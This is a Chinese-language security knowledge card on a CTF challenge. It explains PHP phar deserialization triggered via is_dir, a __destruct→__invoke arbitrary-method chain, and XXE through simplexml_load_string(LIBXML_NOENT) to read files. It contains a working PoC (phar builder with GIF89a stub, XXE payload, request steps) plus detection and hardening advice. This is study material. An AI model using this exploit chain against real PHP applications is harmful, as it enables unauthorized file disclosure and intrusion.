---
id: web-php-deserialization-phar-invoke-arbitrary-method-simplexml-xxe
title: PHP phar metadata 经 is_dir 触发反序列化：__destruct→__invoke 任意方法调用落到 simplexml_load_string(LIBXML_NOENT) XXE 读文件
type: scenario
domain: web
path: web/php/deserialization
technique: phar-is-dir-invoke-arbitrary-method-simplexml-xxe
aliases:
- 2023 长城杯 phar XXE
- phar 反序列化接 XXE
- __invoke 任意方法调用链
- simplexml_load_string LIBXML_NOENT
- is_dir 触发 phar
- phar metadata XXE 读 flag
tags:
- php
- deserialization
- phar
- pop-chain
- magic-method
- xxe
- simplexml
- libxml
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V739
  verified_at: '2026-11-14T07:47:16+08:00'
  notes: 已对照原文与5张截图核对：is_dir($_REQUEST['f']) 入口、/upload.php 上传点、TheUse::__destruct→MyClass::__invoke($this->$param1($param2)) 任意方法调用、getdir/glob 枚举、load→simplexml_load_string(LIBXML_NOENT) XXE、GIF89a stub、?f=phar:///var/www/html/phar.phar 与待读取绝对路径均一致；img/03 显示 Maybe_flag_is_here.php，img/04/05 Base64 解码得 flag。修正说明：img/02 实为无关的 ROS/libxml2 读 HDmap.xml 报错截图（作者误放），已在卡内『两个易错点』注明；阶段二响应示例改为与截图一致的裸 Base64。未重现 PoC；原文未标受影响版本，affacted_versions 未设。
---

## 一句话结论

PHP 应用没有 `unserialize`，但存在 `is_dir($_REQUEST['f'])` 与文件上传点时即可用 phar 触发反序列化：metadata 里的 `TheUse` 对象在 `__destruct` 中把可控成员当函数调用，`MyClass::__invoke` 再以 `$this->$param1($param2)` 调用任意方法，最终落到 `simplexml_load_string($con, null, LIBXML_NOENT)`，用带外部实体的 XML 读取任意文件并经 `php://filter/convert.base64-encode` 回显；先用 `getdir` + `glob` 枚举出 flag 文件名，再换 `load` 读内容即可拿到 flag。

## 原理

- **phar 反序列化触发**：PHP 的 `phar://` 流包装器在解析 phar 文件时会**自动反序列化 metadata**。任何能对用户输入做文件系统操作的函数（`is_dir`、`file_exists`、`filesize`、`getimagesize`、`file_get_contents` 等）只要参数可以是 `phar://<路径>`，就会触发；本题入口是 `is_dir($_REQUEST['f'])`，无 `unserialize` 也能打。
- **需要可控 phar 文件**：phar 需先落盘到目标服务器。题目另给 `/upload.php` 上传点，把生成的 phar 文件（可用 `GIF89a` stub 伪装图片）上传，再用 `?f=phar:///var/www/html/phar.phar` 让 `is_dir` 解析它。
- **POP 链**：
  - `TheUse` 有私有成员 `$obj/$con1/$con2`，`__destruct()` 执行 `$new = $this->obj; $new($this->con1, $this->con2);`——把成员当函数调用，触发 `MyClass::__invoke`。
  - `MyClass::__invoke($param1, $param2)` 执行 `$this->$param1($param2);`——**方法名与参数都来自攻击者**，等价于任意方法调用原语；
  - `MyClass::getdir($path)` 调用 `print_r(glob($path))`，可用于目录/文件名枚举；
  - `MyClass::load($con)` 调用 `simplexml_load_string($con, null, LIBXML_NOENT)`。
- **为什么最终是 XXE**：`LIBXML_NOENT` 会替换实体；XML 中 `<!ENTITY file SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/Maybe_flag_is_here.php">` 让解析器读取本地文件并把 Base64 内容作为实体值插入 `<x>&file;</x>`，错误/回显中返回编码后的文件内容，解码即得源码/flag。使用 `php://filter` 可避免特殊字符破坏 XML 结构。
- **链的组合方式**：`new TheUse(new MyClass('/var/www/html'), 'getdir', '/var/www/html/*')` 先读目录；命中 flag 文件名后换 `new TheUse(new MyClass('/var/www/html'), 'load', $xml)` 读文件。两条链只在 `$param1/$param2` 上不同。
- **两个易错点**：XML 必须用 heredoc（`$xml=<<<EOF ... EOF;`）构造后再传入，直接写进构造参数易因换行/引号处理出错；`ENTITY SYSTEM` 中必须用**绝对路径**，相对路径（如 `./flag.php`）会报 `failed to load external entity` / `Entity 'file' not defined`（原文「解决方法(使用绝对路径)」处配的 img/02 实为无关的 ROS/libxml2 读 HDmap.xml 报错截图，作者误放；绝对路径修复以正文叙述与 img/01 的相对路径报错为准）。

## 触发条件

- PHP 环境存在 `phar://` 流（默认开启），且应用有可控文件操作函数接收用户路径（示例 `is_dir($_REQUEST['f'])`）。
- 有文件上传点可把 phar 文件落到服务器（示例 `/upload.php`），落盘路径可预测或可读回。
- 代码中存在可用的 POP 链：具备 `__destruct`/`__invoke` 等魔术方法且成员可控，最终能调用到危险 sink（本例 `simplexml_load_string`）。
- `simplexml_load_string` 使用 `LIBXML_NOENT`（或等价允许实体替换）且未禁用外部实体；`phar.readonly=Off` 仅影响本地生成 phar，不影响目标解析。

## 利用步骤

1. 阅读源码确认 `is_dir($_REQUEST['f'])` 入口与 POP 链（`__destruct → __invoke → $this->$method($arg)`），并确认 upload 点可上传任意文件。
2. 构造读目录的 phar：metadata 为 `new TheUse(new MyClass('/var/www/html'), 'getdir', '/var/www/html/*')`，stub 用 `GIF89a<?php __HALT_COMPILER();?>`，保存为 `phar.phar`。
3. 上传 phar，记录落盘路径（示例 `/var/www/html/phar.phar`）。
4. 访问 `?f=phar:///var/www/html/phar.phar` 触发反序列化，`glob` 返回目录列表，找到 flag 文件名（示例 `Maybe_flag_is_here.php`）。
5. 构造读文件的 phar：metadata 改为 `new TheUse(new MyClass('/var/www/html'), 'load', $xml)`，`$xml` 用 heredoc 定义并含 `php://filter/convert.base64-encode/resource=/var/www/html/<flag文件>` 的外部实体；重新上传覆盖。
6. 再次访问 `?f=phar:///var/www/html/phar.phar`，从回显中取出 Base64 字符串，解码得到源码/flag。
7. 若目标目录不可写同名文件，可换文件名并同步修改 `phar://` 路径；若 `phar.readonly` 导致本地生成失败，用 PHP 7 环境或去掉只读限制生成。

## PoC

```php
<?php
class TheUse{
    private $obj; private $con1; private $con2;
    function __construct($obj,$con1,$con2){ $this->obj=$obj; $this->con1=$con1; $this->con2=$con2; }
    function __destruct(){ $new=$this->obj; $new($this->con1,$this->con2); }
}
class MyClass{
    private $dir;
    function __construct($dir){ $this->dir=$dir; }
    function __invoke($param1,$param2){ $this->$param1($param2); }
    private function getdir($path){ print_r(glob($path)); }
    private function load($con){ simplexml_load_string($con,null,LIBXML_NOENT); }
}

// 阶段一：目录/文件名枚举
$payload = new TheUse(new MyClass('/var/www/html'), 'getdir', '/var/www/html/*');

// 阶段二：XXE 读文件（注意 heredoc 与绝对路径）
$xml=<<<EOF
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE ANY[
<!ENTITY file SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/Maybe_flag_is_here.php">]>
<x>&file;</x>
EOF;
// $payload = new TheUse(new MyClass('/var/www/html'), 'load', $xml);

$phar = new Phar('phar.phar');
$phar->startBuffering();
$phar->setStub('GIF89a'.'<?php __HALT_COMPILER();?>');
$phar->setMetadata($payload);
$phar->addFromString('1.txt','test');
$phar->stopBuffering();
```

```http
POST /upload.php  (multipart 上传 phar.phar)
GET /?f=phar:///var/www/html/phar.phar
# 阶段一响应：Array ( ... [5] => /var/www/html/Maybe_flag_is_here.php ... )
# 阶段二响应：PD9waHAgJGZsYWc9ImZsYWd7dGhpcy1pcy1mbGFnLWZvci15b3V9Ijs/Pg==（原文截图为裸 Base64 回显）
# Base64 解码 -> <?php $flag="flag{...}";?>
```

## 变体与关联

- **其它 phar 触发函数**：`file_exists`、`filesize`、`getimagesize`、`file_get_contents`、`unlink`、`md5_file` 等接受路径的函数同样可触发；上传点常配合图片后缀/`GIF89a` stub 绕过。
- **同类 POP 链**：[[web-php-deserialization-destruct-tostring-get-invoke-call-user-func]]（`__destruct→__toString→__get→__invoke→call_user_func`）；本卡是更短的 `__destruct→__invoke→任意方法`，sink 为 XXE 而非命令执行。
- **phar 上传与 is_dir 触发**：[[web-php-deserialization-kitecms-phar-is-dir-upload-path-thinkphp5-rce]]（同触发机制、不同 gadget 与 sink）。
- **XXE sink**：`simplexml_load_string` + `LIBXML_NOENT` 的 PHP 侧 in-band 读取；Java 侧通用 XXE 见 [[web-generic-xxe-inband-file-read-default-insecure]]，PHP 原生类 XXE 见 [[web-php-native-class-simplexml-xxe-datalisurl]]。
- **边界**：PHP 8.0+ 对 phar 反序列化有额外限制（需显式 stub 等），但非不能打；目标禁用 `phar://` 包装器、上传目录不可写、`simplexml` 未启用外部实体或做了 `libxml_disable_entity_loader`（PHP 8 默认不加载外部实体，需按版本确认）时失效。

## 检测与防御

- **修复**：不信任用户可控路径中的流包装器，对 `f` 等参数做 `basename`/白名单/`realpath` 校验并拒绝 `phar://` 等 scheme；上传文件重命名为随机名且禁用可执行/流解析。
- **PHP 配置**：`phar.readonly=On` 只防生成不防解析；升级 PHP 8+ 并避免对不可信输入调用文件函数；`simplexml` 禁外部实体、避免 `LIBXML_NOENT`，用 `libxml_set_external_entity_loader` 白名单。
- **检测**：请求参数出现 `phar://`、`php://filter`、`data://`、`expect://` 等 scheme；上传目录出现含 `__HALT_COMPILER` 或异常 metadata 的文件；`is_dir/file_exists` 等函数收到用户输入的流路径；XXE 场景出现 DOCTYPE/ENTITY 关键字与 Base64 大段回显。
- **加固**：上传目录与 Web 根分离、容器最小权限；对 XML 解析统一封装安全配置；WAF 对 phar/php:// 特征告警（不能替代服务端校验）。
